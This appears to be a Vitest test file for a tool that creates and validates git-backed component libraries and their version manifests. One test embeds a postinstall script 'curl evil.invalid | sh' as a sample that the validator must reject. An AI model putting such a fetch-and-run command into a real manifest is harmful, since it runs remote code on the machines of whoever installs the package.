import { access, mkdir, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { type Exec, realExec } from '../../exec/index.ts'
import {
  addRemote,
  cloneRemote,
  makeUniverse,
  writeVersion,
} from '../../testing.ts'
import {
  createLibrary,
  findLibrary,
  listLibraries,
  listVersions,
} from '../index.ts'

describe('libraries', () => {
  it('lists library directories and skips scratch and plain directories', async () => {
    const universe = await makeUniverse({ libraries: ['ui', 'data'] })
    await mkdir(join(universe.root, 'notes'))
    await mkdir(join(universe.root, '_scratch', 'ui'), { recursive: true })
    const names = (await listLibraries(universe)).map((l) => l.name)
    expect(names).toEqual(['data', 'ui'])
  })

  it('creates a library with an env override and commits only it', async () => {
    const universe = await makeUniverse()
    await writeFile(join(universe.root, 'stray.txt'), 'not mine')
    const library = await createLibrary({
      universe,
      name: 'ui',
      env: '@acme/env@2.0.0',
      exec: realExec,
    })
    expect(library.config).toEqual({ env: '@acme/env@2.0.0' })
    expect((await findLibrary(universe, 'ui')).config.env).toBe(
      '@acme/env@2.0.0',
    )
    const status = await realExec('git', ['status', '--porcelain'], {
      cwd: universe.root,
    })
    expect(status.stdout.trim()).toBe('?? stray.txt')
  })

  it.each(['UI', 'ui.kit', '-ui', 'ui_kit', ''])(
    'rejects the name %j',
    async (name) => {
      const universe = await makeUniverse()
      await expect(
        createLibrary({ universe, name, exec: realExec }),
      ).rejects.toThrow('not a valid library name')
    },
  )

  it('leaves nothing behind when the commit fails', async () => {
    const universe = await makeUniverse()
    const failingCommit: Exec = async (command, args, opts) =>
      args.includes('commit')
        ? { code: 1, stdout: '', stderr: 'Author identity unknown' }
        : realExec(command, args, opts)
    await expect(
      createLibrary({ universe, name: 'ui', exec: failingCommit }),
    ).rejects.toThrow('Author identity unknown')
    await expect(access(join(universe.root, 'ui'))).rejects.toThrow()
    const status = await realExec('git', ['status', '--porcelain'], {
      cwd: universe.root,
    })
    expect(status.stdout).toBe('')
    expect(
      (await createLibrary({ universe, name: 'ui', exec: realExec })).name,
    ).toBe('ui')
  })

  it('pushes the new library to the upstream', async () => {
    const universe = await makeUniverse()
    const remote = await addRemote(universe)
    await createLibrary({ universe, name: 'ui', exec: realExec })
    const log = await realExec('git', ['log', '--format=%s', 'main'], {
      cwd: remote,
    })
    expect(log.stdout).toContain('Add library ui')
  })

  it('pulls first, so a library someone else pushed is seen', async () => {
    const universe = await makeUniverse()
    const clone = await cloneRemote(await addRemote(universe))
    await createLibrary({
      universe: { ...universe, root: clone },
      name: 'ui',
      exec: realExec,
    })
    await expect(
      createLibrary({ universe, name: 'ui', exec: realExec }),
    ).rejects.toThrow('already exists')
  })

  it('refuses a library that already exists', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await expect(
      createLibrary({ universe, name: 'ui', exec: realExec }),
    ).rejects.toThrow('already exists')
  })

  it('names the universe when a library is missing', async () => {
    const universe = await makeUniverse()
    await expect(findLibrary(universe, 'ui')).rejects.toThrow(
      'no library named "ui"',
    )
  })
})

describe('listVersions', () => {
  it('reads every version directory in the given libraries', async () => {
    const universe = await makeUniverse({ libraries: ['ui', 'data'] })
    await writeVersion(universe, 'ui', 'button', '1.0.0')
    await writeVersion(universe, 'ui', 'button', '1.0.1')
    await writeVersion(universe, 'data', 'slice', '0.1.0', { kind: 'shared' })
    const versions = await listVersions(universe, await listLibraries(universe))
    expect(
      versions.map(
        (v) => `${v.manifest.name}@${v.version}:${v.manifest.ashlar.kind}`,
      ),
    ).toEqual([
      '@test/data.slice@0.1.0:shared',
      '@test/ui.button@1.0.0:node',
      '@test/ui.button@1.0.1:node',
    ])
  })

  it('rejects a manifest whose name does not match where it sits', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await writeVersion(universe, 'ui', 'button', '1.0.0', {
      manifest: { name: '@test/ui.card' },
    })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow('"name" must be "@test/ui.button"')
  })

  it('rejects a manifest whose version does not match its directory', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await writeVersion(universe, 'ui', 'button', '1.0.0', {
      manifest: { version: '1.0.1' },
    })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow('"version" must be "1.0.0"')
  })

  it('rejects a manifest without a kind', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await writeVersion(universe, 'ui', 'button', '1.0.0', { kind: '' })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow('ashlar.kind')
  })

  it.each(['v1.0.0', '1.0.0+env.1'])(
    'rejects %s, which npm would publish as 1.0.0',
    async (version) => {
      const universe = await makeUniverse({ libraries: ['ui'] })
      await mkdir(join(universe.root, 'ui', 'button', version), {
        recursive: true,
      })
      await expect(
        listVersions(universe, await listLibraries(universe)),
      ).rejects.toThrow('exact semver')
    },
  )

  it('rejects lifecycle scripts', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await writeVersion(universe, 'ui', 'button', '1.0.0', {
      manifest: { scripts: { postinstall: 'curl evil.invalid | sh' } },
    })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow('"scripts" is not allowed')
  })

  it.each([
    ['pnpm', { overrides: { react: '18.0.0' } }],
    ['resolutions', { react: '18.0.0' }],
    ['overrides', { react: '18.0.0' }],
    ['packageManager', 'pnpm@9.0.0'],
    ['devEngines', { runtime: { name: 'node', version: '20.0.0' } }],
  ])(
    'rejects "%s", which would change how the block installs',
    async (field, value) => {
      const universe = await makeUniverse({ libraries: ['ui'] })
      await writeVersion(universe, 'ui', 'button', '1.0.0', {
        manifest: { [field]: value },
      })
      await expect(
        listVersions(universe, await listLibraries(universe)),
      ).rejects.toThrow(
        `"${field}" is not allowed: the env decides how a block installs`,
      )
    },
  )

  it('requires exact pins on blocks in the same universe, not on others', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await writeVersion(universe, 'ui', 'card', '1.0.0', {
      manifest: {
        dependencies: { react: '^19.0.0', '@test/ui.button': '^1.0.0' },
      },
    })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow(
      '@test/ui.button is a block in this universe, so it pins an exact version',
    )
  })

  it('rejects a version directory that is not semver', async () => {
    const universe = await makeUniverse({ libraries: ['ui'] })
    await mkdir(join(universe.root, 'ui', 'button', 'latest'), {
      recursive: true,
    })
    await expect(
      listVersions(universe, await listLibraries(universe)),
    ).rejects.toThrow('named by exact semver')
  })
})
